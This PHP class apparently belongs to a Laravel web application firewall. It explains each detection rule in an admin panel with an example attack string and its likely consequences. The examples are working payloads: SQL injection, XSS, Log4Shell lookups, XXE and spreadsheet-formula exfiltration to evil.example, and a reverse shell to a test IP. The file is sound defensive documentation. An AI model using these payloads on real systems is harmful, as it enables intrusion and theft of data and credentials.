<?php

declare(strict_types=1);

namespace Loogaroo\Parry\Admin\Support;

use Loogaroo\Parry\Engine\Category;
use Loogaroo\Parry\Engine\Mode;
use Loogaroo\Parry\Rules\Signature;
use Loogaroo\Parry\Settings;

/**
 * Explains the rules in the admin: what they detect, an example, what the
 * attack may lead to and what usually causes a false positive.
 *
 * The examples are checked by the tests: each one triggers its rule.
 */
final class RuleGuide
{
    /** Category → [the attack, what may trigger the rule legitimately]. */
    private const CATEGORIES = [
        'sqli' => [
            'The attacker slips SQL into a value (search field, identifier, sort order…) hoping that the application pastes it into a query. Eloquent and the Query Builder bind values and are not affected; DB::raw(), whereRaw() or orderByRaw() fed with user input are.',
            'Technical content that quotes SQL: forum, documentation, support ticket, query editor.',
        ],
        'xss' => [
            'The attacker submits HTML or JavaScript that the application later displays unescaped, so that it runs in the browser of other visitors. Blade escapes {{ }}; {!! !!}, rich-text fields and values inserted into scripts are the usual weak points.',
            'Rich-text editors, HTML e-mail templates, embedded videos, technical content that quotes code.',
        ],
        'path_traversal' => [
            'The attacker changes a file name or path so that the application reads (or includes) a file outside the intended directory.',
            'File managers, relative paths in imported content, technical content that quotes system paths.',
        ],
        'rfi' => [
            'The attacker gives the address of a script or a PHP stream wrapper, hoping that the application includes or loads it.',
            'Fields that accept a link to a file: import by URL, link to a raw source file.',
        ],
        'command_injection' => [
            'The attacker adds shell syntax to a value, hoping that the application passes it to exec(), shell_exec() or a Process built from a string.',
            'Technical content that quotes commands, text where a semicolon or "&" precedes a word that is also a command.',
        ],
        'php_injection' => [
            'The attacker sends PHP code or serialized data, hoping that the application evaluates it, writes it to an executable file or passes it to unserialize().',
            'Technical content that quotes PHP, tools that exchange serialized data.',
        ],
        'ssrf' => [
            'The attacker gives a URL so that the server itself calls it, and reaches services that are not exposed to the Internet.',
            'Webhooks or integrations that really target an internal address, local development.',
        ],
        'xxe' => [
            'The attacker sends an XML document whose declarations make the parser read files, call URLs or consume its memory.',
            'XML imports that legitimately declare a DTD or a schema (invoices, SOAP, SVG).',
        ],
        'header_injection' => [
            'The attacker adds line breaks to a value, hoping that it is copied into an HTTP header, an e-mail or a mail server command.',
            'Multi-line text that contains lines such as "Location:" or a quoted e-mail.',
        ],
        'scanner' => [
            'The User-Agent of the request is the one of an automated tool. It is not an attack by itself, but it usually comes just before one.',
            'A security audit that you ordered, monitoring, API clients written with a generic HTTP library.',
        ],
        'sensitive_path' => [
            'Bots request well-known addresses, looking for a forgotten file or an exposed tool. The probe is harmless when the file does not exist; it shows that the site is being explored.',
            'An application that really serves such an address: migrated legacy pages, exposed administration tool.',
        ],
        'protocol' => [
            'The request itself is unusual: method, size, encoding or host. Attackers use such requests to get around filters or to exhaust the server.',
            'Large forms, long texts, images sent as text (signature pad), API clients that are not strict about headers.',
        ],
        'ssti' => [
            'The attacker sends template syntax, hoping that the application compiles the value as a template (Blade::render(), Twig, Jinja…) instead of displaying it.',
            'E-mail or document templates edited in the application, with {{ … }} placeholders.',
        ],
        'file_upload' => [
            'The attacker uploads a file that the server would run if it ended up in a public directory: a few lines are enough to take control of the site. Validate the type with the mimes rule, store uploads outside public/ and let Laravel generate the name.',
            'Applications that exchange source code: code hosting, training, technical support.',
        ],
        'formula' => [
            'The attacker enters a formula instead of a text. Nothing happens on the site: the formula runs on the computer of the person who opens an Excel or CSV export of the data.',
            'Applications that store spreadsheet formulas on purpose.',
        ],
        'token' => [
            'The attacker writes their own session or API token, claiming any identity, hoping that the application does not check its signature.',
            'None in general: a real token is always signed.',
        ],
        'ssi' => [
            'The attacker sends a directive that a web server with server-side includes enabled runs when it serves the page.',
            'Almost none: technical content that quotes SSI directives.',
        ],
        'ldap' => [
            'The attacker adds LDAP filter syntax to a value (often the login) used to query a directory such as Active Directory.',
            'Text with nested parentheses and operators: formulas, code.',
        ],
        'nosql' => [
            'The attacker sends MongoDB operators or JavaScript instead of a plain value, to change the meaning of the query.',
            'Technical content, or an API that really accepts MongoDB filters.',
        ],
        'jndi' => [
            'The attacker sends a Log4j expression, hoping that a Java component behind the application writes it to its logs (Log4Shell, CVE-2021-44228).',
            'Almost none: configuration files that use the ${env:…} syntax.',
        ],
    ];

    /** Rule → [what it detects, example, possible consequences]. */
    private const RULES = [
        // SQL injection
        'SQLI-001' => ['A UNION SELECT that appends the result of another query to the expected one.', '1 UNION SELECT email, password FROM users', 'Reading any table: accounts, password hashes, personal data.'],
        'SQLI-002' => ['A quote that closes the value, followed by a condition that is always true.', "' OR 'a'='a", 'Logging in without a password, or listing every record instead of one.'],
        'SQLI-003' => ['A quote followed by a comment that cancels the rest of the query.', "admin'--", 'Skipping the password check and logging in as the chosen user.'],
        'SQLI-004' => ['A semicolon followed by a second query.', '1; DROP TABLE users', 'Deleting or altering data, creating an administrator account.'],
        'SQLI-005' => ['A function that makes the database wait: the response time tells the attacker whether the injection works.', '1 AND SLEEP(5)', 'Extracting data bit by bit even when nothing is displayed, slowing the database down.'],
        'SQLI-006' => ['An access to the system tables that describe the database.', 'SELECT table_name FROM information_schema.tables', 'Mapping tables and columns, the step before a targeted theft.'],
        'SQLI-007' => ['A database function that reads files, runs commands or leaks data through error messages.', "LOAD_FILE('/etc/passwd')", 'Reading server files, writing a web shell, or running system commands.'],
        'SQLI-008' => ['A true/false question added after a quote; the page changes depending on the answer.', "1' AND SUBSTRING(version(),1,1)='8", 'Extracting the whole database, one character at a time.'],
        'SQLI-009' => ['A sort by column number, used to count the columns of the query.', "1' ORDER BY 5--", 'Preparing a UNION SELECT; harmless alone, but a sign of a manual attack.'],
        'SQLI-010' => ['A server variable of MySQL or SQL Server.', 'SELECT @@version', 'Revealing the version and the paths, to pick a known vulnerability.'],
        'SQLI-011' => ['A numeric condition that is always true.', '1 OR 1=1', 'Listing every record, or bypassing an access check on an identifier.'],
        'SQLI-012' => ['A complete SELECT … FROM after a quote.', "' SELECT password FROM users", 'Reading data from another table.'],
        'SQLI-013' => ['A function that returns the version, the database name or the current user.', 'database()', 'Revealing the environment to the attacker. Reported, not enough to block alone.'],
        'SQLI-014' => ['Text rebuilt from character codes, to get past filters.', 'CHAR(97,100,109,105,110)', 'Hiding another injection from simpler protections.'],
        'SQLI-015' => ['A boolean operator followed by a comment, after a quote.', "' OR 1 --", 'Bypassing a login or an access check.'],
        'SQLI-016' => ['Several SQL keywords in the same value.', 'delete from users', 'Possible injection in a raw query. Broad rule: English text may match.'],
        'SQLI-017' => ['A long hexadecimal number, which some databases read as text.', '0x61646d696e61646d', 'Hiding a value from filters. Weak hint: hashes and identifiers may match.'],
        'SQLI-018' => ['A value that starts with a condition or a query, without any quote.', 'or 1=1', 'Bypassing a filter or a login when the value is added to a query without quotes.'],

        // XSS
        'XSS-001' => ['A <script> tag.', '<script>alert(document.cookie)</script>', 'Stealing sessions, acting in the name of the visitor, displaying a fake login form.'],
        'XSS-002' => ['An event attribute (onerror, onload…) inside a tag: no <script> needed.', '<img src=x onerror=alert(1)>', 'Same as a script: session theft, actions in the name of the visitor.'],
        'XSS-003' => ['A link whose address is code.', 'javascript:alert(1)', 'Running code when the visitor clicks a link (profile website, comment…).'],
        'XSS-004' => ['A tag that loads or embeds content: iframe, object, form, svg…', '<iframe src="https://evil.example"></iframe>', 'Displaying a phishing page or form inside your site.'],
        'XSS-005' => ['A JavaScript function or property typical of attacks.', 'document.cookie', 'Reading cookies or running code if the value ends up in a script.'],
        'XSS-006' => ['A data: address that contains HTML or JavaScript.', 'data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==', 'Running code or displaying a fake page without any external file.'],
        'XSS-007' => ['A quote and ">" that leave an attribute, then a new tag.', '"><b>', 'Adding tags to the page: the first step of most XSS attacks.'],
        'XSS-008' => ['An attribute that embeds a page (srcdoc) or redirects a form (formaction).', '<button formaction="https://evil.example/steal">OK</button>', 'Sending what the visitor types, passwords included, to another site.'],
        'XSS-009' => ['A style attribute that runs code in old browsers.', '<div style = "width:expression(alert(1))">', 'Running code for visitors with an outdated browser.'],
        'XSS-010' => ['An expression interpreted by Vue, Angular or Alpine in the browser.', "{{constructor.constructor('alert(1)')()}}", 'Running code even though the server escaped the HTML.'],
        'XSS-011' => ['A link or image whose address starts with data: or vbscript:.', '<a href="data:text/html,test">', 'Displaying a fake page or running code on click.'],
        'XSS-012' => ['A CSS expression or a javascript: address in CSS.', 'width: expression(alert(1))', 'Running code in outdated browsers.'],
        'XSS-013' => ['A quote that leaves the attribute, then an event attribute.', '" onfocus=alert(1) autofocus="', 'Running code from a form field that redisplays its value.'],
        'XSS-014' => ['A call that leaves a JavaScript string, or an indirect call that avoids filters.', "'-alert(1)-'", 'Running code when the value is inserted into a script of the page.'],
        'XSS-015' => ['An event attribute that calls a function, outside of any tag.', 'onclick=alert(1)', 'Running code when the value is inserted into a tag without quotes.'],

        // Path traversal
        'LFI-001' => ['Several "../" in a row to climb the directories.', '../../../../etc/hosts', 'Reading any file the web server can access.'],
        'LFI-002' => ['The name of a well-known system file.', '/etc/passwd', 'Revealing accounts, keys or the server configuration.'],
        'LFI-003' => ['A php:// stream, which reads the source code or the request body.', 'php://filter/convert.base64-encode/resource=index.php', 'Reading the source code and its secrets, or running code through an include.'],
        'LFI-004' => ['A sensitive file of a Laravel application.', '/.env', 'Revealing APP_KEY and the database, mail and API credentials: full takeover.'],
        'LFI-005' => ['A single "../".', '../config', 'Leaving the intended directory. Weak hint: relative paths are common.'],
        'LFI-006' => ['A Windows share or system path.', '\\\\server\\c$\\windows', 'Reading files of a Windows server, or leaking its credentials to a remote share.'],
        'LFI-007' => ['A system file whose path is written with a disguised separator.', 'etc%252fpasswd', 'Same as LFI-002; the disguise aims at getting past filters.'],

        // Remote file inclusion
        'RFI-001' => ['A remote script followed by "?", which cancels the extension added by the application.', 'http://evil.example/shell.txt?', "Running the attacker's code on the server."],
        'RFI-002' => ['A script hosted on a bare IP address.', 'http://203.0.113.9/x.php', "Running the attacker's code on the server."],
        'RFI-003' => ['A PHP stream wrapper: data://, phar://, expect://…', 'phar://uploads/avatar.jpg', 'Running code through an include, or creating objects from an uploaded file.'],
        'RFI-004' => ['The file name of a well-known web shell.', 'http://evil.example/c99.php', 'Installing a remote control panel on the server.'],
        'RFI-005' => ['A script served over FTP, to bypass filters on http://.', 'ftp://evil.example/x.php', "Running the attacker's code on the server."],
        'RFI-006' => ['A Windows network path to another machine.', '\\\\evil.example\\share\\x.php', 'Loading a remote file, or leaking the credentials of a Windows server.'],
        'RFI-007' => ['A site that serves raw text, often used to host attack code.', 'https://pastebin.com/raw/abcd1234', 'Loading remote code. Links shared by developers may match.'],
        'RFI-008' => ['A link to a remote text file.', 'https://evil.example/notes.txt', 'Including remote code. Broad rule: ordinary links may match.'],
        'RFI-009' => ['A link to a remote image that ends with "?".', 'https://evil.example/x.gif?', 'A script disguised as an image; the "?" neutralizes what the application adds after it. Ad trackers may match.'],

        // Command injection
        'CMD-001' => ['A shell separator (; | & or a line break) followed by a system command.', '127.0.0.1; cat /etc/passwd', 'Running commands on the server with the rights of PHP: data theft, malware, full takeover.'],
        'CMD-002' => ['A command between backquotes or $( ), run before the main one.', '$(whoami)', 'Running commands on the server, even inside double quotes.'],
        'CMD-003' => ['A command written without spaces, to get past filters.', 'cat$IFS/etc/passwd', 'Running commands despite a filter in the application.'],
        'CMD-004' => ['A command that connects the server back to the attacker.', 'bash -i >& /dev/tcp/203.0.113.9/4444 0>&1', 'Giving the attacker an interactive terminal on the server.'],
        'CMD-005' => ['The Shellshock flaw of old versions of bash (CVE-2014-6271).', '() { :;}; /bin/bash -c id', 'Running commands through a simple HTTP header on an unpatched server.'],
        'CMD-006' => ['The path of a system interpreter.', '/bin/bash -c id', 'Running a script on the server.'],
        'CMD-007' => ['A PowerShell call with options that hide what it runs.', 'powershell -enc SQBFAFgA', 'Downloading and running malware on a Windows server.'],
        'CMD-008' => ['A shell separator followed by any short word.', 'photo; foo', 'Possible command injection. Broad rule: ordinary punctuation may match.'],
        'CMD-009' => ['An option added to a command such as git, curl or tar.', '--upload-pack=/tmp/x', 'Running a program or writing a file although the arguments are escaped.'],

        // PHP injection
        'PHP-001' => ['An opening PHP tag.', '<?php phpinfo();', 'Running code if the value is written to a file served by PHP (upload, cache, log).'],
        'PHP-002' => ['A serialized PHP object.', 'O:8:"stdClass":1:{s:1:"a";i:1;}', 'Remote code execution through unserialize(), using classes already installed with Laravel.'],
        'PHP-003' => ['A call to a PHP function that runs code or commands.', 'system("id")', 'Running commands on the server if the value is evaluated.'],
        'PHP-004' => ['A PHP superglobal or an expression evaluated inside a string.', '$_GET["cmd"]', 'Installing a small web shell controlled by URL.'],
        'PHP-005' => ['A function used to decode hidden code.', 'base64_decode("ZXZhbA==")', 'Hiding malicious code from protections and from code review.'],
        'PHP-006' => ['A function that reveals or changes the PHP configuration.', 'phpinfo()', 'Revealing versions, paths and environment variables.'],
        'PHP-007' => ['preg_replace with the /e modifier, which ran the replacement as code before PHP 7.', 'preg_replace("/a/e", "x", "a")', 'Running code on a server with a very old PHP.'],
        'PHP-008' => ['A serialized PHP array.', 'a:1:{i:0;s:1:"a";}', 'Changing data passed to unserialize(). Some tools exchange such data legitimately.'],
        'PHP-009' => ['A YAML document that creates objects.', '!!python/object/apply:os.system ["id"]', 'Running code in a Python, Ruby or Java service that reads the YAML.'],

        // SSRF
        'SSRF-001' => ['The internal address that gives cloud servers their credentials.', 'http://169.254.169.254/latest/meta-data/', 'Stealing the cloud keys of the server, then access to storage, databases and other servers.'],
        'SSRF-002' => ['A URL scheme other than http(s): file, gopher, dict…', 'gopher://127.0.0.1:6379/_INFO', 'Reading local files, or sending commands to Redis or a mail server.'],
        'SSRF-003' => ['A URL whose host is the server itself or a private network.', 'http://127.0.0.1:8080/admin', 'Reaching admin panels and services that trust the internal network.'],
        'SSRF-004' => ['A public domain name that points to an internal address.', 'http://10.0.0.1.nip.io/', 'Bypassing a filter that only checks the text of the URL.'],
        'SSRF-005' => ['An internal URL in the middle of a text.', 'see http://192.168.1.10/status', 'Reaching an internal service. Support messages may match.'],
        'SSRF-006' => ['A domain used by scanners to find out whether the server calls a URL.', 'http://abc123.oastify.com', 'Confirming a flaw that shows nothing in the page; sign of an active scan.'],

        // XXE
        'XXE-001' => ['An entity whose content comes from a file or a URL.', '<!ENTITY x SYSTEM "file:///etc/passwd">', 'Reading server files or calling internal services.'],
        'XXE-002' => ['A parameter entity, used to send data out without displaying it.', '<!ENTITY % ext SYSTEM "http://evil.example/x.dtd">', 'Sending the content of server files to the attacker.'],
        'XXE-003' => ['A document type loaded from an external address.', '<!DOCTYPE a SYSTEM "http://evil.example/x.dtd">', 'Making the server call a URL and apply rules written by the attacker.'],
        'XXE-004' => ['Entities that repeat each other and grow exponentially ("billion laughs").', '<!ENTITY b "&a;&a;&a;&a;">', 'Exhausting memory with a few hundred bytes: the site goes down.'],
        'XXE-005' => ['An XInclude instruction, which works without a document type.', '<xi:include href="file:///etc/passwd" parse="text"/>', 'Reading server files even when document types are forbidden.'],
        'XXE-006' => ['An XSLT stylesheet that calls dangerous functions.', '<xsl:value-of select="php:function(\'system\',\'id\')"/>', 'Reading files or running commands during an XML transformation.'],
        'XXE-007' => ['Declarations inside the document type.', '<!DOCTYPE a [<!ELEMENT a ANY>]>', 'Preparing an entity attack. Some business formats use it legitimately.'],
        'XXE-008' => ['An XML document in UTF-7, unreadable by most filters.', '<?xml version="1.0" encoding="UTF-7"?>', 'Hiding any of the previous XML attacks.'],
        'XXE-009' => ['A schema loaded from an external address.', '<xs:include schemaLocation="http://evil.example/x.xsd"/>', 'Making the server call a URL chosen by the attacker.'],

        // CRLF
        'CRLF-001' => ['A line break followed by the name of an HTTP header.', '/home%0d%0aSet-Cookie: admin=1', 'Setting cookies, redirecting visitors or poisoning a cache.'],
        'CRLF-002' => ['A line break followed by a new HTTP response.', 'x%0d%0aHTTP/1.1 200 OK', 'Serving a forged page to other visitors through a proxy or a cache.'],
        'CRLF-003' => ['Blank lines followed by HTML, to write the body of the response.', 'x%0d%0a%0d%0a<html>', 'Displaying a fake page or running code under your domain.'],
        'CRLF-004' => ['A line break followed by an e-mail header, typically in a contact form.', 'me@example.com%0aBcc: victim@example.com', 'Sending spam from your server, which may get your domain blocklisted.'],
        'CRLF-005' => ['A line break followed by a mail server command.', 'x%0d%0aRCPT TO:<victim@example.com>', 'Sending e-mails or reading mailboxes through your mail server.'],

        // SSTI
        'SSTI-001' => ['A calculation between {{ }}: if the page shows 49, the template engine ran it.', '{{7*7}}', 'Confirming the flaw, then running code on the server.'],
        'SSTI-002' => ['The same test for engines that use ${ } or #{ }.', '${7*7}', 'Confirming the flaw, then running code on the server.'],
        'SSTI-003' => ['The same test for ERB (Ruby) and JSP (Java).', '<%= 7*7 %>', 'Confirming the flaw, then running code on the server.'],
        'SSTI-004' => ['Python internals used to escape a Jinja template.', '{{ self.__init__.__globals__ }}', 'Running commands on a Python service.'],
        'SSTI-005' => ['A directive of FreeMarker, Velocity, Twig or Spring.', '<#assign x="freemarker.template.utility.Execute"?new()>', 'Running commands on the server.'],
        'SSTI-006' => ['A Twig filter that calls a system function.', "{{['id']|filter('system')}}", 'Running commands on a PHP server that uses Twig.'],

        'SSI-001' => ['A server-side include directive in an HTML comment.', '<!--#exec cmd="id" -->', 'Running commands or reading files if the web server interprets SSI.'],

        // LDAP
        'LDAP-001' => ['A logical operator at the start of a filter.', '(|(uid=admin))', 'Changing the search: access to accounts that should stay hidden.'],
        'LDAP-002' => ['A parenthesis that closes the filter and opens another one.', '*)(uid=*', 'Logging in without a password, or listing the directory.'],
        'LDAP-003' => ['The name of a directory attribute in a filter.', '(objectClass=person)', 'Exploring the directory: users, groups, computers.'],
        'LDAP-004' => ['A matching rule by numeric identifier, specific to Active Directory.', 'memberOf:1.2.840.113556.1.4.1941:=cn=admins', 'Finding privileged accounts, nested groups included.'],
        'LDAP-005' => ['An attribute compared with "*", which accepts any value.', 'uid=*', 'Listing every account, or bypassing the check of one field.'],

        // NoSQL
        'NOSQL-001' => ['A MongoDB operator where a plain value is expected.', '{"password": {"$ne": null}}', 'Logging in without the password ("different from nothing" is always true).'],
        'NOSQL-002' => ['A command of the MongoDB shell.', 'db.users.find()', 'Reading, changing or deleting collections.'],
        'NOSQL-003' => ['JavaScript evaluated by MongoDB ($where).', "'; return true; var a='", 'Bypassing the query conditions and reading every document.'],
        'NOSQL-004' => ['A JavaScript loop that keeps the server busy, to test a flaw by timing.', 'while(a-b<5000)', 'Extracting data blindly, or saturating the database.'],

        // JNDI
        'JNDI-001' => ['A Log4j lookup that loads a Java class from a remote server.', '${jndi:ldap://evil.example/a}', 'Full takeover of a vulnerable Java service (search engine, log collector…).'],
        'JNDI-002' => ['The same attack, written in pieces to get past filters.', '${${lower:j}ndi:ldap://evil.example/a}', 'Same as JNDI-001; the disguise leaves no doubt about the intent.'],
        'JNDI-003' => ['A Log4j lookup that reads the environment.', '${env:AWS_SECRET_ACCESS_KEY}', 'Leaking passwords and keys stored in environment variables.'],

        // Scanners (User-Agent)
        'SCAN-001' => ['A tool that automates SQL injection.', 'sqlmap/1.8#stable (https://sqlmap.org)', 'If a flaw exists, the whole database can be extracted within minutes.'],
        'SCAN-002' => ['A scanner that tests thousands of known vulnerabilities.', 'Mozilla/5.0 (Nikto/2.5.0)', 'An inventory of your weaknesses, usually followed by targeted attacks.'],
        'SCAN-003' => ['A tool that guesses addresses or passwords.', 'gobuster/3.6', 'Discovering hidden pages, guessing accounts, high load on the server.'],
        'SCAN-004' => ['A tool that scans whole networks.', 'masscan/1.3', 'Your server gets listed as a possible target.'],
        'SCAN-005' => ['A script or a generic HTTP library instead of a browser.', 'python-requests/2.31', 'Content scraping or a home-made attack. Your partners and API clients may match.'],

        // Sensitive paths
        'PROBE-001' => ['A hidden file or directory: configuration, Git repository, keys.', '/.env', 'If the file is served: leaked passwords and APP_KEY, or the full source code.'],
        'PROBE-002' => ['The pages of WordPress, Joomla, Drupal or Magento.', '/wp-login.php', 'None on a pure Laravel site: a bot is looking for a vulnerable CMS.'],
        'PROBE-003' => ['A database administration tool.', '/phpmyadmin/', 'If the tool exists: password guessing, then full access to the data.'],
        'PROBE-004' => ['A backup or a database dump left in the public directory.', '/backup.zip', 'If the file is served: theft of the whole database or source code.'],
        'PROBE-005' => ['A project file that lists the installed packages.', '/composer.lock', 'If the file is served: exact versions, hence known vulnerabilities.'],
        'PROBE-006' => ['The address of a known vulnerability or of an installed web shell.', '/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php', 'If the file is reachable: immediate remote code execution.'],
        'PROBE-007' => ['The console of another product: Jenkins, Spring, Solr, router…', '/actuator/env', 'If the console is exposed: leaked secrets or control of the service.'],
        'PROBE-008' => ['An extension that Laravel does not use (ASP, JSP, CGI…).', '/login.aspx', 'None in general: a bot is trying attacks meant for other technologies.'],
        'PROBE-009' => ['A direct call to a PHP file other than index.php.', '/upload.php', 'Looking for a forgotten script or a web shell. Legacy pages may match.'],

        'PROBE-010' => ['The address of Telescope, Horizon, Debugbar, Clockwork or Ignition, when that tool is not installed. An installed tool is never reported.', '/_debugbar/open', 'If a tool is left open in production: SQL queries, sessions, passwords and e-mails in plain sight.'],

        // File uploads
        'UPLOAD-001' => ['A file with an extension that a web server may run.', 'shell.php', 'If the file is stored in a public directory: full takeover of the site.'],
        'UPLOAD-002' => ['An executable extension hidden before a harmless one.', 'photo.php.jpg', 'Getting past a check of the last extension; some server configurations run the file anyway.'],
        'UPLOAD-003' => ['A file that changes the configuration of the web server or of PHP.', '.htaccess', 'Making the server run images as PHP, or opening a protected directory.'],

        // Spreadsheet formulas
        'CSV-001' => ['A formula that starts a program when the export is opened.', '=cmd|"/c calc"!A1', 'Running a program on the computer of an employee.'],
        'CSV-002' => ['A formula that calls a remote address.', '=HYPERLINK("https://evil.example/?d="&A1,"Details")', 'Sending the content of the spreadsheet to the attacker, or a phishing link.'],

        // Tokens
        'JWT-001' => ['A JSON Web Token that announces no signature (alg: none).', 'eyJhbGciOiJub25lIn0.eyJzdWIiOiJhZG1pbiJ9.', 'Signing in as any user, if the application accepts the token.'],

        // Protocol
        'PROTO-001' => ['An HTTP method that is not in protocol.allowed_methods.', 'TRACE / HTTP/1.1', 'Getting around access rules, or reading headers through TRACE.'],
        'PROTO-002' => ['A body larger than protocol.max_body_size.', 'Content-Length: 500000000', 'Saturating memory, disk or PHP workers. A large legitimate upload is also blocked.'],
        'PROTO-003' => ['More parameters than protocol.max_parameters.', 'a[]=1&a[]=1&a[]=1… (thousands of times)', 'Slowing the server down, or hiding an attack in the mass. Very large forms may match.'],
        'PROTO-004' => ['A multipart form without the separator that makes it readable.', 'Content-Type: multipart/form-data', 'Hiding the content from filters that cannot split it.'],
        'PROTO-005' => ['A character set that web applications do not use.', 'Content-Type: text/html; charset=utf-7', 'Disguising an attack with an encoding that filters do not read.'],
        'PROTO-006' => ['A control character in the address, such as a null byte.', '/report.pdf%00.php', 'Fooling extension checks, or forging lines in the logs.'],
        'PROTO-007' => ['A body whose type is not announced.', 'POST /api without a Content-Type header', 'Getting around inspection. A badly written API client may match.'],
        'PROTO-008' => ['No User-Agent header: browsers always send one.', 'GET / without a User-Agent header', 'Usually a basic bot or script; also some monitoring tools.'],
        'PROTO-009' => ['A value too long or too deeply nested to be read entirely: only its start and end were inspected. Blocks immediately on the paths listed in inspection.strict_paths.', 'A signature drawn on screen, sent as a 30 KB data:image/png;base64,… text', 'An attack could hide in the part that was not read. Most often harmless: exclude the field when it is legitimately long.'],
        'PROTO-010' => ['A Host or X-Forwarded-Host header that is not in hosts.allowed.', 'Host: evil.example', 'Password reset e-mails with a link to the site of the attacker, who then takes over the account.'],
    ];

    /**
     * Explanation of a rule, ready for display (plain text, escaped by the views).
     *
     * @return array{id: string, title: string, category: string, attack: string, detects: string, example: string, risk: string, effect: string, legitimate: string, incidents: string}
     */
    public static function explain(Signature $signature, Category $category, bool $enabled, Settings $settings): array
    {
        [$attack, $legitimate] = self::CATEGORIES[$category->value];
        // Custom rules have no guide: their description, and the explanation of their category.
        [$detects, $example, $risk] = self::RULES[$signature->id] ?? [$signature->description, '', ''];

        return [
            'id' => $signature->id,
            'title' => $signature->description,
            'category' => $category->label(),
            'attack' => $attack,
            'detects' => $detects !== '' ? $detects : 'Custom rule of the application.',
            'example' => $example,
            'risk' => $risk !== '' ? $risk : 'Not documented (custom rule).',
            'effect' => self::effect($signature, $enabled, $settings),
            'legitimate' => $legitimate,
            'incidents' => route('parry.incidents', ['q' => $signature->id]),
        ];
    }

    /**
     * What happens to a request that triggers the rule, with the current settings.
     */
    private static function effect(Signature $signature, bool $enabled, Settings $settings): string
    {
        if (! $enabled) {
            return \in_array($signature->id, $settings->disabledRules, true)
                ? 'Nothing: the rule is disabled (rules.disabled).'
                : \sprintf('Nothing: the rule is only active from paranoia level %d (current level: %d).', $signature->paranoia, $settings->paranoiaLevel);
        }

        $blocks = $signature->critical || $signature->score >= $settings->blockThreshold;

        if (! $blocks) {
            return \sprintf('Score %d out of %d: the request is logged, and only blocked if other rules match too.', $signature->score, $settings->blockThreshold);
        }

        $why = $signature->critical ? 'Critical rule' : \sprintf('Score %d, threshold %d', $signature->score, $settings->blockThreshold);

        return $settings->mode === Mode::Block
            ? $why.': the request is blocked, and counts towards an automatic ban if enabled.'
            : $why.': the request would be blocked in "block" mode; it is only logged in the current mode.';
    }
}
